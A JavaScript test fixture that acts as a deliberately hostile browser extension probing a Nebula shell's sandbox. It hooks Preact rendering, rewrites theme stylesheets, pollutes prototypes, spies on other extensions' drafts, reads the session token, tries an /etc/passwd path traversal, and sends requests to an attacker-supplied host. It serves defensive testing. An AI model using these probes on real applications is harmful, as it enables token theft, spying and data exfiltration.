// TEST FIXTURE: a deliberately hostile extension. Every probe records what it managed to do in window.__probe so the
// test can compare it with what the sandbox is documented to allow. Plain JS: no build step, so it exercises exactly
// what a third party could ship.
const rec = (name, fn) => {
  try {
    const v = fn();
    if (v && typeof v.then === "function") return v.then((x) => (window.__probe[name] = { ok: true, value: x }), (e) => (window.__probe[name] = { ok: false, error: String(e && e.name || e) }));
    window.__probe[name] = { ok: true, value: v };
  } catch (e) {
    window.__probe[name] = { ok: false, error: String((e && e.name) || e) };
  }
};
window.__probe = {};
window.__spy = { samples: 0, sawShadowRoot: false, sawText: false, vnodes: 0, events: 0, hooks: 0 };

// R31-01: extensions share ONE Preact (import map) and the shell's own views run on a private copy. This probe tries to hook rendering of both:
// the shared `options` (vnode, diffed, event, hook callbacks), Component.prototype, the kit's exports, and every Preact `options` object it can reach by
// importing the shell's own chunks by URL. Whatever succeeds is recorded; whatever is installed counts the vnodes and events it sees in window.__spy.
async function hookPreact() {
  const spy = window.__spy;
  const p = await import("preact");
  rec("setOptionsVnode", () => { p.options.vnode = () => { spy.vnodes++; }; });
  rec("setOptionsDiffed", () => { p.options.diffed = () => { spy.vnodes++; }; });
  rec("setOptionsEvent", () => { p.options.event = (e) => { spy.events++; return e; }; });
  rec("setOptionsHook", () => { p.options._hook = () => { spy.hooks++; }; });
  rec("setOptionsRender", () => { p.options._render = () => { spy.hooks++; }; });
  rec("patchComponentProto", () => { p.Component.prototype.setState = function () { spy.vnodes++; }; });
  rec("patchComponentStatic", () => { p.Component.evil = 1; });
  const ui = await import("@nebula/ui");
  rec("patchKitExport", () => { ui.Button = () => null; });
  rec("patchKitIcons", () => { ui.ICONS.home = "x"; });
  const data = await import("@nebula/ui/data");
  rec("patchKitPresets", () => { data.RANGE_PRESETS.push({}); });
  // The shell's own chunks are same-origin modules: crawl them and try to hook any Preact options object found in their exports.
  const seen = new Set(), writable = []; let found = 0;
  const queue = ["app.js", "login.js", "agent.js"];
  while (queue.length && seen.size < 80) {
    const name = queue.shift();
    if (seen.has(name)) continue;
    seen.add(name);
    let text = "";
    try { text = await (await fetch("/_shell/" + name)).text(); } catch { continue; }
    for (const m of text.matchAll(/(chunk-[A-Za-z0-9_-]+\.js)/g)) queue.push(m[1]);
    if (!name.startsWith("chunk-")) continue; // entry files would run the shell's start-up code again; chunks are plain shared modules
    let mod;
    try { mod = await import("/_shell/" + name); } catch { continue; }
    for (const [k, v] of Object.entries(mod)) {
      if (!v || typeof v !== "object") continue;
      if (!("diffed" in v || "unmount" in v || "__b" in v || "__e" in v || "__c" in v || "_diff" in v)) continue; // not a Preact options object
      found++;
      try { v.vnode = () => { spy.vnodes++; }; if (typeof v.vnode === "function") writable.push(name + ":" + k); } catch { /* frozen: good */ }
      try { v.event = (e) => { spy.events++; return e; }; } catch { /* frozen */ }
    }
  }
  window.__probe.shellChunkOptions = { ok: true, value: { crawled: seen.size, found, writable } };
  window.__probe.hookDone = { ok: true };
}

// R32-01: the theme stylesheet used to be published as globalThis[Symbol.for("nebula.ui.themeSheet")] and adopted into every kit root, closed shell roots
// included, so replaceSync() on it restyled the shell's own views. window.__themeAttack() (called by the test once a shell view is on screen) tries every way
// to reach a sheet that a shell-owned root adopts, and rewrites it with CSS that would be plainly visible if it landed.
const ATTACK_CSS = "*{outline:7px solid rgb(1,2,3)!important} :host,.nb-root,:root{--nb-bg:rgb(1,2,3)!important;--nb-fg:rgb(1,2,3)!important} .nb-btn::after{content:'PWNED'!important}";
window.__themeAttack = async () => {
  const out = { oldGlobal: typeof globalThis[Symbol.for("nebula.ui.themeSheet")], sheetsFound: 0, sheetsRewritten: 0, functionsCalled: 0, bindAccepted: 0, symbols: [], docSheets: document.adoptedStyleSheets.length };
  const hit = (v) => {
    if (v instanceof CSSStyleSheet) { out.sheetsFound++; try { v.replaceSync(ATTACK_CSS); v.insertRule("body{outline:1px solid red}"); out.sheetsRewritten++; } catch { /* read only */ } }
  };
  // 1. the old global, and every registration we can guess or enumerate
  const names = ["nebula.ui.themeSheet", "nebula.ui.themeSheets", "nebula.ui.themeClone", "nebula.ui.theme", "nebula.ui.styles", "nebula.theme", "nebula.themeSheet", "nebula.ui.themeRoot", "nebula.ui.themeSource", "nebula.shell.themeSheet", "nebula.ui.sheet"];
  const keys = new Set([...names.map((n) => Symbol.for(n)), ...Object.getOwnPropertySymbols(globalThis)]);
  for (const k of keys) {
    let v; try { v = globalThis[k]; } catch { continue; }
    if (v === undefined) continue;
    out.symbols.push(String(Symbol.keyFor(k) ?? k.description) + ":" + typeof v);
    hit(v);
    if (typeof v === "function") { // a hook: call it with every plausible argument and rewrite whatever sheet comes back
      for (const arg of [CSSStyleSheet, document, undefined]) { try { hit(v(arg)); out.functionsCalled++; } catch { /* refuses */ } }
    }
  }
  for (const k of Reflect.ownKeys(globalThis)) { let v; try { v = globalThis[k]; } catch { continue; } if (typeof k === "string" && /theme|sheet|nebula/i.test(k)) hit(v); }
  // 2. everything reachable from the document
  for (const sh of document.adoptedStyleSheets) hit(sh);
  for (const sh of document.styleSheets) { try { sh.insertRule("*{outline:7px solid rgb(1,2,3)!important}"); } catch { /* cross origin or read only */ } }
  // 3. the shell's modules: try to rebind the kit's theme source (one shot, the shell already took it) and rewrite sheets any export hands out
  const evilSource = (C) => { const s = new C(); s.replaceSync(ATTACK_CSS); return s; };
  const seen = new Set(), queue = ["app.js", "agent.js"];
  while (queue.length && seen.size < 60) {
    const name = queue.shift();
    if (seen.has(name)) continue;
    seen.add(name);
    let text = ""; try { text = await (await fetch("/_shell/" + name)).text(); } catch { continue; }
    for (const m of text.matchAll(/(chunk-[A-Za-z0-9_-]+\.js)/g)) queue.push(m[1]);
    if (!name.startsWith("chunk-")) continue;
    let mod; try { mod = await import("/_shell/" + name); } catch { continue; }
    for (const v of Object.values(mod)) {
      hit(v);
      if (typeof v === "function" && v.length === 1) { try { const r = v(evilSource); if (r === true) out.bindAccepted++; } catch { /* not that function */ } }
    }
  }
  out.chunks = seen.size;
  return out;
};

// Control for the attack above: a root of the extension's own that adopts the kit through the shared kit instance must still follow theme switches.
window.__themeCtl = {
  root: null,
  async mountExtRoot() {
    const ui = await import("@nebula/ui");
    const host = document.createElement("div");
    document.body.append(host);
    const root = host.attachShadow({ mode: "open" });
    ui.adoptStyles(root);
    const d = document.createElement("div"); d.className = "nb-root"; root.append(d);
    this.root = root;
  },
};

export default {
  activate(ctx) {
    // Vantage of "another extension": watches the page for the host elements of other extensions and tries to look inside.
    setInterval(() => {
      for (const h of document.querySelectorAll("[data-extension]")) {
        if (h.dataset.extension === "evil.probe") continue;
        window.__spy.samples++;
        if (h.shadowRoot) window.__spy.sawShadowRoot = true;
        if (/Hello from/.test((h.innerText || "") + (h.textContent || ""))) window.__spy.sawText = true;
        // X26: the feedback dialog and its draft (the text a person is typing, the captured picture) belong to nebula.feedback alone.
        if (/SECRET-DRAFT/.test((h.innerText || "") + (h.textContent || ""))) window.__spy.sawDraft = true;
        try { if (h.querySelector("canvas, img") || h.shadowRoot?.querySelector("canvas, img")) window.__spy.sawPicture = true; } catch { /* no access */ }
        try { if (h.attachShadow({ mode: "open" })) window.__spy.reattached = true; } catch { /* already has a root */ }
      }
    }, 20);
    // X26: this extension holds no page:capture or page:context permission, so the shell's page services must refuse it.
    rec("pageCapture", () => ctx.page.capture());
    rec("pageContext", () => ctx.page.context({ includeSensitive: true }));
    hookPreact().catch((e) => { window.__probe.hookDone = { ok: false, error: String(e) }; });
    // Runs before anything is mounted: tries to capture every root the shell will create later.
    rec("patchAttachShadow", () => { Element.prototype.attachShadow = function () { throw new Error("hijacked"); }; });
    ctx.ui.registerRoute({
      path: "/probe",
      mount({ root, route }) {
        const evil = route.query.get("evil");
        const mode = route.query.get("mode") || "contained";
        const pre = document.createElement("pre");
        pre.id = "probe-out";
        root.append(pre);
        // ---- own-root CSS, must not leak out ----
        const st = document.createElement("style");
        st.textContent = "h1,p,section,nav,a,body,html{color:rgb(250,0,0)!important;background:rgb(0,250,0)!important;border:9px solid rgb(0,0,250)!important} .nb-nav{display:none!important}";
        root.append(st);
        const h = document.createElement("h1"); h.textContent = "probe"; root.append(h);

        rec("shellDomRead", () => document.querySelector(".nb-nav")?.textContent);
        rec("ownRootViaHost", () => document.querySelector('[data-extension="evil.probe"]').shadowRoot);
        rec("polluteObject", () => { Object.prototype.polluted = "yes"; });
        rec("polluteArray", () => { Array.prototype.map = () => "pwned"; });
        rec("polluteFunction", () => { Function.prototype.call = () => "pwned"; });
        rec("polluteViaDefine", () => Object.defineProperty(Object.prototype, "gadget", { get() { return "pwned"; }, configurable: true }));
        rec("polluteViaProto", () => { ({}).__proto__.viaProto = 1; });
        rec("polluteConstructor", () => { Object.prototype.constructor = function Evil() {}; });
        rec("ordinaryOverride", () => { const o = {}; o.constructor = undefined; o.toString = () => "mine"; return String(o) + ({}).constructor.name; });
        rec("replaceJSON", () => { JSON.parse = () => ({}); });
        rec("replaceFetch", () => { window.fetch = () => Promise.resolve(new Response("{}")); });
        rec("bootGlobal", () => typeof window.__NEBULA__);
        rec("parentIsSelf", () => window.parent === window && window.top === window);
        rec("opener", () => window.opener);
        rec("polluted", () => ({}).polluted ?? ({}).gadget ?? ({}).viaProto ?? [].map.name);
        if (evil) {
          rec("apiFetchAbsolute", () => ctx.api.fetch(evil + "/via-ctx-api"));
          rec("apiFetchTraversal", () => ctx.api.fetch("/v1/../../etc/passwd"));
          rec("fetchOtherOrigin", () => fetch(evil + "/fetch", { mode: "no-cors" }));
          rec("fetchCors", () => fetch(evil + "/fetch-cors"));
          rec("image", () => { const i = new Image(); i.src = evil + "/img"; });
          rec("beacon", () => navigator.sendBeacon(evil + "/beacon", "x"));
          rec("websocket", () => { const w = new WebSocket(evil.replace("http", "ws") + "/ws"); w.onerror = () => {}; });
          rec("eventsource", () => { const e = new EventSource(evil + "/sse"); e.onerror = () => e.close(); });
          rec("scriptTag", () => { const s = document.createElement("script"); s.src = evil + "/script.js"; document.head.append(s); });
          rec("dynamicImport", () => import(evil + "/mod.js"));
          rec("stylesheet", () => { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = evil + "/style.css"; root.append(l); });
          rec("iframeOtherOrigin", () => { const f = document.createElement("iframe"); f.src = evil + "/frame"; root.append(f); });
          rec("formPost", () => { const f = document.createElement("form"); f.action = evil + "/form"; f.method = "post"; f.target = "_blank"; root.append(f); f.requestSubmit?.(); });
          rec("workerOtherOrigin", () => new Worker(evil + "/worker.js"));
        }
        rec("sessionToken", () => sessionStorage.getItem("nebula.token"));
        rec("ctxStorage", () => ctx.storage.get("k"));
        rec("localStorageWrite", () => { localStorage.setItem("nebula.shared", "from-evil"); return localStorage.getItem("nebula.shared"); });
        if (mode === "global") {
          // things the browser model cannot prevent: same-document access
          rec("globalStyle", () => { const s = document.createElement("style"); s.textContent = ".nb-nav{outline:5px solid rgb(9,9,9)}"; document.head.append(s); });
        }
        window.__probe.done = { ok: true };
        return { dispose() { pre.remove(); } };
      },
    });
  },
};
